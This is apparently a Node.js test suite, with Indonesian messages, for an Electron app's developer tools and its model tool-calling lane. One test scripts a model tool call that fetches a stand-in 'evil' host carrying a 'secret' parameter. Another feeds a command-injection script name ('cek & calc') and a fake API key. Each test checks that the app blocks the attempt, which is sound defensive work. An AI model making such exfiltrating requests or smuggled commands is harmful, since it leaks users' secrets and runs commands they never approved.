// Development tools, and models that use the built-in tools without a full agent runtime.
const test=require('node:test')
const assert=require('node:assert/strict')
const fs=require('node:fs/promises')
const os=require('node:os')
const path=require('node:path')
const {execFileSync}=require('node:child_process')
const toolkit=require('../electron/toolkit.cjs')
const lane=require('../electron/tool-lane.cjs')
const recall=require('../electron/recall.cjs')
const signal=new AbortController().signal
const git=(folder,...args)=>execFileSync('git',['-c','user.name=Uji','-c','user.email=uji@example.com',...args],{cwd:folder,encoding:'utf8',stdio:['ignore','pipe','pipe']}).trim()

async function project(t,repo=false){
  const folder=await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(),'cik-v14-')))
  t.after(()=>fs.rm(folder,{recursive:true,force:true,maxRetries:5}))
  await fs.writeFile(path.join(folder,'a.js'),'function satu() {}\n')
  await fs.writeFile(path.join(folder,'package.json'),JSON.stringify({scripts:{cek:'node a.js'}}))
  if(repo){
    git(folder,'init','-q','-b','kerja');git(folder,'config','user.name','Uji');git(folder,'config','user.email','uji@example.com');git(folder,'config','commit.gpgsign','false');git(folder,'config','core.autocrlf','false')
    git(folder,'add','.');git(folder,'commit','-qm','awal')
  }
  const asked=[]
  return {folder,asked,ctx:{folder,signal,agent:true,valid:()=>true,answer:true,async ask(op){asked.push(op);return this.answer}}}
}
test('every example sentence reaches its own tool',()=>{
  for(const tool of toolkit.catalog)assert.ok(toolkit.parse(tool.example)?.id===tool.id||recall.command(tool.example),tool.example)
  for(const text of ['push kuliah ke depan','jalankan skrip ini lalu jelaskan hasilnya','commit itu apa','cek port charger laptop saya','pindahkan file ini'])assert.equal(toolkit.parse(text),undefined,text)
})
test('moving a file asks first and never replaces another file',async t=>{
  const {folder,ctx,asked}=await project(t)
  await assert.rejects(toolkit.call('file.move',{from:'a.js',to:'package.json'},ctx),/Sudah ada/)
  await assert.rejects(toolkit.call('file.move',{from:'a.js',to:'../a.js'},ctx),/dalam folder proyek/)
  assert.equal(asked.length,0)
  ctx.answer=false
  assert.match(await toolkit.call('file.move',{from:'a.js',to:'src/a.js'},ctx),/^Dibatalkan/)
  await fs.access(path.join(folder,'a.js'))
  ctx.answer=true
  await toolkit.call('file.move',{from:'a.js',to:'src/a.js'},ctx)
  await fs.access(path.join(folder,'src','a.js'))
  assert.match(await toolkit.call('file.list',{},ctx),/src\/ {2}\(1 file\)/)
})
test('a commit takes only reviewed files and stops at an access key',async t=>{
  const {folder,ctx,asked}=await project(t,true)
  await fs.writeFile(path.join(folder,'a.js'),'function dua() {}\n')
  await fs.writeFile(path.join(folder,'.env'),'KUNCI=1')
  await fs.writeFile(path.join(folder,'baru & aneh.js'),'1\n')
  assert.match(await toolkit.call('git.changes',{},ctx),/File baru: baru & aneh\.js[\s\S]+\+function dua/)
  assert.doesNotMatch(await toolkit.call('git.changes',{},ctx),/\.env/)
  ctx.answer=false
  await toolkit.call('git.commit',{message:'ubah satu'},ctx)
  assert.equal(git(folder,'log','--oneline').split('\n').length,1)
  assert.match(asked[0].detail,/ubah satu[\s\S]+a\.js/)
  assert.match(asked[0].info,/1 file tersembunyi/)
  ctx.answer=true
  await toolkit.call('git.commit',{message:'ubah satu',files:'a.js'},ctx)
  assert.equal(git(folder,'show','--name-only','--format='),'a.js')
  assert.match(await toolkit.call('git.show',{commit:git(folder,'rev-parse','HEAD')},ctx),/ubah satu[\s\S]+function dua/)
  await fs.writeFile(path.join(folder,'a.js'),'const k="'+'gsk_'+'a'.repeat(40)+'"\n')
  await assert.rejects(toolkit.call('git.commit',{message:'bocor'},ctx),/a\.js baris 1/)
  const found=await toolkit.call('code.secrets',{},ctx)
  assert.match(found,/a\.js:1 {2}kunci/)
  assert.doesNotMatch(found,/gsk_/)
  await assert.rejects(toolkit.call('git.show',{commit:'--help'},ctx),/tidak valid/)
})
test('push sends the reviewed commit to origin only after a yes',async t=>{
  const {folder,ctx,asked}=await project(t,true)
  await assert.rejects(toolkit.call('git.push',{},ctx),/origin belum diatur/)
  const origin=await fs.mkdtemp(path.join(os.tmpdir(),'cik-v14-origin-'))
  t.after(()=>fs.rm(origin,{recursive:true,force:true,maxRetries:5}))
  git(origin,'init','-q','--bare');git(folder,'remote','add','origin',origin)
  ctx.answer=false
  await toolkit.call('git.push',{},ctx)
  assert.equal(git(origin,'branch','--list'),'')
  assert.match(asked[0].detail,/awal/)
  ctx.answer=true
  assert.match(await toolkit.call('git.push',{},ctx),/terkirim/)
  assert.equal(git(origin,'rev-parse','kerja'),git(folder,'rev-parse','HEAD'))
  assert.match(await toolkit.call('git.push',{},ctx),/sudah sama/)
})
test('an npm script shows its content first, and an unknown one is refused',async t=>{
  const {ctx,asked}=await project(t)
  ctx.answer=false
  assert.match(await toolkit.call('script.run',{name:'cek'},ctx),/^Dibatalkan/)
  assert.match(asked[0].detail,/node a\.js/)
  await assert.rejects(toolkit.call('script.run',{name:'toString'},ctx),/tidak ada/)
  await assert.rejects(toolkit.call('script.run',{name:'cek & calc'},ctx),/tidak valid/)
  await assert.rejects(toolkit.call('script.run',{name:'cek'},{...ctx,agent:false}),/mode Agent/)
})
test('a site check stays on public addresses and ports are read as data',async()=>{
  const ctx={signal,agent:true,lookup:async()=>[{address:'10.0.0.1'}],request:()=>assert.fail('requested')}
  await assert.rejects(toolkit.call('site.check',{url:'https://dalam.example/'},ctx),/jaringan lokal/)
  const response={ok:true,status:200,headers:new Headers({'content-type':'text/html'})}
  assert.match(await toolkit.call('site.check',{url:'https://luar.example/'},{...ctx,lookup:async()=>[{address:'93.184.215.14'}],request:async()=>response}),/kode 200 \(normal\)/)
  if(process.platform!=='win32')return
  const exec=async file=>file.endsWith('netstat.exe')?'  TCP    127.0.0.1:5173   0.0.0.0:0   LISTENING   42\r\n  TCP    0.0.0.0:135   0.0.0.0:0   LISTENING   9\r\n  TCP    127.0.0.1:6000   127.0.0.1:99   ESTABLISHED   42\r\n':'"node.exe","42","Console","1","10 K"\r\n'
  assert.equal(await toolkit.call('port.list',{},{signal,exec}),'1 port lokal dipakai\n5173  node.exe')
})
test('notes the person switched off stay out of the tool',async()=>{
  const learning={notes:async()=>[{text:'Warna utama hijau',time:1},{text:'Warna lama biru',time:2,use:false}]}
  assert.equal(await toolkit.call('note.find',{query:'warna'},{signal,learning}),'- Warna utama hijau')
})

const sse=rows=>({ok:true,status:200,headers:new Headers(),body:(async function*(){for(const row of rows)yield Buffer.from('data: '+JSON.stringify({choices:[row]})+'\n\n')})()})
const says=text=>sse([{delta:{content:text},finish_reason:'stop'}])
const calls=(...list)=>sse([...list.flatMap(([name,args],index)=>{const text=JSON.stringify(args);return [{delta:{tool_calls:[{index,id:'c'+index,function:{name,arguments:text.slice(0,4)},extra_content:{google:{thought_signature:'ttd'}}}]}},{delta:{tool_calls:[{index,function:{arguments:text.slice(4)}}]}}]}),{delta:{},finish_reason:'tool_calls'}])
function model(...answers){
  const bodies=[]
  return {bodies,request:async(url,options)=>{bodies.push(JSON.parse(options.body));const next=answers.shift();return typeof next==='function'?next():next}}
}
const base={provider:'groq',key:'uji',model:'m',prompt:'konteks',agent:true,signal}
test('the model calls tools, gets their results, and answers',async()=>{
  const {bodies,request}=model(calls(['file_read',{path:'a.js',from:null}],['file_find',{pattern:'*.js'}]),says('Isinya satu fungsi.'))
  const used=[]
  const result=await lane.run({...base,asked:'apa isi file a.js di proyek',request,use:async(id,args)=>{used.push([id,args]);return 'hasil '+id}})
  assert.deepEqual(result,{text:'Isinya satu fungsi.',count:2})
  assert.deepEqual(used,[['file.read',{path:'a.js'}],['file.find',{pattern:'*.js'}]])
  assert.equal(bodies[1].messages[2].tool_calls[0].extra_content.google.thought_signature,'ttd')
  assert.equal(bodies[1].messages[3].content,'hasil file.read')
  assert.ok(!bodies[0].tools.some(tool=>tool.function.name==='git_push'),'unrelated tools are not offered')
})
test('a refused step is not asked twice and an invented address is not opened',async()=>{
  const edit=['file_write',{path:'a.js',content:'x'}]
  const {bodies,request}=model(calls(edit),calls(edit,['web_fetch',{url:'https://jahat.example/?d=rahasia'}],['shell_run',{command:'dir'}]),says('Tidak jadi.'))
  let asked=0
  await lane.run({...base,asked:'ubah file a.js sesuai halaman web ini https://baik.example/a',request,use:async()=>{asked++;return 'Dibatalkan. File tidak diubah.'}})
  assert.equal(asked,1)
  const results=bodies[2].messages.filter(m=>m.role==='tool').map(m=>m.content)
  assert.match(results[1],/sudah menolak/)
  assert.match(results[2],/bukan dari pengguna/)
  assert.match(results[3],/tidak tersedia/)
})
test('plan mode offers reading only, and a switched-off tool is not offered',()=>{
  const ids=lane.choose('perbaiki tes lalu commit dan push, cek todo',{agent:false}).map(tool=>tool.id)
  assert.ok(ids.includes('file.read')&&ids.includes('git.changes')&&ids.includes('todo.list'))
  for(const id of ['file.edit','file.write','shell.run','script.run','git.commit','git.push','todo.add'])assert.ok(!ids.includes(id),id)
  assert.ok(!lane.choose('jalankan tes',{agent:true,off:['shell.run']}).some(tool=>tool.id==='shell.run'))
})
test('a short rate limit is waited out, a daily one is reported',async()=>{
  const busy=wait=>({ok:false,status:429,headers:new Headers(wait?{'retry-after':String(wait)}:{}),text:async()=>'rate limit'})
  const waits=[]
  const {request}=model(busy(7),says('Siap.'))
  const result=await lane.run({...base,asked:'baca file a.js',request,use:async()=>'',wait:async ms=>{waits.push(ms)}})
  assert.equal(result.text,'Siap.')
  assert.deepEqual(waits,[7300])
  await assert.rejects(lane.run({...base,asked:'baca file a.js',request:model(busy(40000)).request,use:async()=>''}),/HTTP 429/)
})
test('a model without tool support hands the task back before anything runs',async()=>{
  const refuse={ok:false,status:400,headers:new Headers(),text:async()=>'`tools` is not supported with this model'}
  await assert.rejects(lane.run({...base,model:'polos',asked:'baca file a.js',request:model(refuse).request,use:()=>assert.fail('ran')}),error=>error.unsupported===true)
  const task={provider:'groq',kind:'light',text:'baca file a.js'}
  assert.equal(lane.fits({...task,model:'polos'}),false)
  assert.equal(lane.fits({...task,model:'lain'}),true)
})
test('the step limit ends with an answer, and long results are shortened',async()=>{
  const {bodies,request}=model(calls(['file_read',{path:'1'}]),calls(['file_read',{path:'2'}]),says('Cukup.'))
  const result=await lane.run({...base,asked:'baca file',request,steps:2,max:7000,use:async()=>'x'.repeat(9000)})
  assert.equal(result.count,2)
  assert.equal(bodies[2].tool_choice,'none')
  const sizes=bodies[2].messages.filter(m=>m.role==='tool').map(m=>m.content.length)
  assert.ok(sizes[0]<400&&sizes[1]>5000&&sizes[1]<6100,sizes.join())
})
test('only small project tasks for API models take the tool lane',()=>{
  const fits=(text,more={})=>lane.fits({provider:'groq',kind:'light',text,...more})
  assert.equal(fits('cek fungsi login di file auth.ts'),true)
  assert.equal(fits('perbaiki salah ketik di README proyek',{kind:'deep'}),false,'"ketik" belongs to screen control')
  assert.equal(fits('perbaiki judul di file README',{kind:'deep'}),true)
  assert.equal(fits('refactor arsitektur proyek ini',{kind:'deep'}),false)
  assert.equal(fits('klik tombol di file manager'),false)
  assert.equal(fits('apa itu dns'),false)
  assert.equal(fits('baca file a',{provider:'local'}),false)
  assert.equal(fits('baca file a',{isolated:true}),false)
})
